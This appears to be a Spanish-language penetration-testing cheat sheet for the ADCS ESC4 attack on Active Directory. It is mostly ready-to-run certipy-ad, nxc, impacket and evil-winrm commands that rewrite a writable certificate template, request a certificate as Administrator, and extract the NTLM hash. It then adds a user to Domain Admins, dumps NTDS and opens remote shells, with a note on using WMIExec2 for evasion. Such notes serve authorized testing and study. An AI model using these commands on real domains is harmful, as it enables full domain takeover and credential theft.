# ADCS Attacks 

Tags: #Windows #PrivEsc #ESC #Linux #ADCS #ESC4 

# ESC4 - Vulnerable Certificate Template Access Control

## ¿Por qué funciona?

* Los templates son **objetos en AD** (partición Configuration) → tienen ACLs como cualquier otro objeto
* Si tenemos permisos de escritura sobre el template, podemos **modificar su configuración** (EKU, flags, enrollment rights, approval)
* La CA lee la configuración del template **al momento de la petición** → el cambio aplica de inmediato
* Modificamos el template para que cumpla **ESC1** → pedimos certificado como Domain Admin

! **Siempre** respaldar la configuración original y restaurarla después (`-save-configuration` / `-write-configuration`)
! Modificar un template en un cliente real deja rastro → avisar en el reporte

---

El usuario tiene permisos peligrosos sobre el objeto del template en AD. Puede modificarlo para hacerlo vulnerable (normalmente a ESC1) y luego explotarlo.

Requisitos (al menos uno):
* **FullControl** sobre el template
* **WriteOwner** → cambiar el dueño a nosotros → luego modificar DACL
* **WriteDacl** → darnos permisos completos
* **WriteProperty** / **GenericWrite** → modificar atributos del template directamente

Además:
* **Enabled** → `True` (el template debe estar publicado en una CA)


Ejemplo: 

* El icono en BloodHound, la **plantilla de certificado (Certificate Template)** aparece representada con el **icono de un certificado/documento** color morado.

- CA_SVC → MemberOf → CERT PUBLISHERS → GenericAll → DunderMifflinAuthentication
- Si el usuario en BloodHound pertenece al grupo **CA-OPERATOS o CERT PUBLISHERS** puede ser propenso al ESC4.  
* El usuario en su **Display Name = Certification Authority**

En BloodHound si se tiene permisos de **GenericAll** sobre la `CertTemplate`.

## Enumeración General 

```bash 
# Buscar certificados vulnerables 
❯ certipy-ad find -u 'user' -p 'P@$$w0rd123!' -dc-ip IP_DC -vulnerable -stdout

Donde se obtiene:
	- CA Name 
	- Template Name  
	- Enrollment Rights -> (Quién puede solicitar el certificado directamente)

# En el comando Find se obtiene algo similar 
NOTA:
	[*] Checking web enrollment for CA 'Orion-CA' @ 'COMET.orion.local'

Donde:
	Certificate Authorities
	    CA Name     : Orion-CA            → -ca
	    DNS Name    : COMET.orion.local   → -target

Paso 0:
# Obtener el SID
❯ certipy-ad account -u user@domain.local -p 'P@$$w0rd123!' -dc-ip IP_DC -user administrator read
```

## ESC 4: Forma 1 - AD Moderno

```bash 
Paso 1:
# Guardar la configuración original en un archivo Json
❯ certipy-ad template -u 'user@domain.local' -p 'P@$$w0rd123!' -dc-ip IP_DC -template 'Template_Name' -save-configuration Original.json

	# u = Usuario con los privilegios sobre el Template 
	# p = Password del usuario con privilegios
	# template = Nombre de la plantilla vulnerable 

Paso 2:
# Modificar la plantilla vulnerable (ESC4) para volverlo ESC1
❯ certipy-ad template -u 'user@domain.local' -p 'P@$$w0rd123!' -dc-ip IP_DC -template 'Template_Name' -write-default-configuration

	# Escribir 'Y' para sobreescribir la plantilla 
```

```bash 
Paso 3:
# Solicitar un certificado como Administrador 
❯ certipy-ad req -u 'user@domain.local' -p 'P@$$w0rd123!' -dc-ip IP_DC -ca 'CA_Name' -target DNS_Name -template 'Template_Name' -upn administrator@domain.local -sid S-1-5-21-3085872742-570972823-736764132-500

Paso 4:
Opción 1
# Autenticarse con el certificado obtenido y obtener el hash NTLM 
❯ certipy-ad auth -pfx administrator.pfx -domain domain.local -dc-ip IP_DC

Opción 2
# Autenticarse con el certificado obtenido y obtener una shell ldap
❯ certipy-ad auth -pfx administrator.pfx -dc-ip IP_DC -ldap-shell 
	❯ add_user_to_group <user> "Domain Admins"   # Agregar un usuario 
	❯ exit   # Salir


Paso 5:
Opción 1
# Verificar las credenciales 
❯ nxc smb IP_DC -u administrator -H 7a8d4e04986afa8ed4060f75e5a0b3ff

Opción 2
# Verificar si se ha agregado el usuario 
❯ nxc smb IP_DC -u user -p 'P@$$w0rd123!'


Paso 6:
# Ingresar al server 
❯ impacket-wmiexec -hashes LM:NThash administrator@IP_DC
❯ impacket-psexec administrator@<IP> -hashes :NThash
❯ evil-winrm -i IP_DC -u user -p 'P@$$w0rd123!'


NOTA:
	- Si no funciona utilizar 'WMIExec2' para la evasión y conexión mediante WMI
	- Puede que el usuario 'Administrator' no funcione, por lo que se debe de ver en Bloodhound que otros usuarios son admin y emitir el certificaado a su nombre. 


Paso 7:
# Revertir el template a su configuraación original 
❯ certipy-ad template -u user@domain.local -p 'P@$$w0rd123!' -dc-ip IP_DC -template 'Template_Name' -write-default-configuration Original.json 
```

## ESC 4: Forma 2 - AD antiguo

```bash 
Paso 1:
# Guardar la configuración original en un archivo Json
❯ certipy-ad template -u 'user@domain.local' -p 'P@$$w0rd123!' -dc-ip IP_DC -template 'DunderMifflinAuthentication' -save-configuration Original.json

	# u = Usuario con los privilegios sobre el Template 
	# p = Password del usuario con privilegios
	# template = Nombre de la plantilla vulnerable 

Paso 2:
# Modificar la plantilla vulnerable (ESC4) para volverlo ESC1
❯ certipy-ad template -u 'user@domain.local' -p 'P@$$w0rd123!' -dc-ip IP_DC -template 'DunderMifflinAuthentication' -write-default-configuration

	# Escribir 'Y' para sobreescribir la plantilla 
```

```bash 
Paso 3: Si el AD es antiguo usar esto
# Solicitar un certificado como Administrador 
❯ certipy-ad req -u 'user@domain.local' -p 'P@$$w0rd123!' -dc-ip IP_DC -ca 'CA' -template 'DunderMifflinAuthentication' -upn 'Administrator@domain.local' -target IP_DC

	# ca = Certificate Authority (CA), se obtiene del comando 'find' 
	# upn = Es la identidad que quieres que represente el certificado (Administrator)

NOTA:
	- Se obtiene un archivo llamado 'administrator.pfx'

Paso 4:
# Autenticarse usando el certificado obtenido y obtener el HASH NTLM
❯ certipy-ad auth -pfx administrator.pfx -dc-ip IP_DC

Paso 5:
# Conectarse al server como Administrator 
❯ nxc smb IP_DC -u Administrator -H 7a8d4e04986afa8ed4060f75e5a0b3ff --ntds 
❯ impacket-psexec administrator@<IP> -hashes :NThash
❯ evil-winrm -i IP_DC -u Administrator -H 7a8d4e04986afa8ed4060f75e5a0b3ff


NOTA:
	- Si no funciona utilizar 'WMIExec2' para la evasión y conexión mediante WMI
	- Puede que el usuario 'Administrator' no funcione, por lo que se debe de ver en Bloodhound que otros usuarios son admin y emitir el certificaado a su nombre. 
```


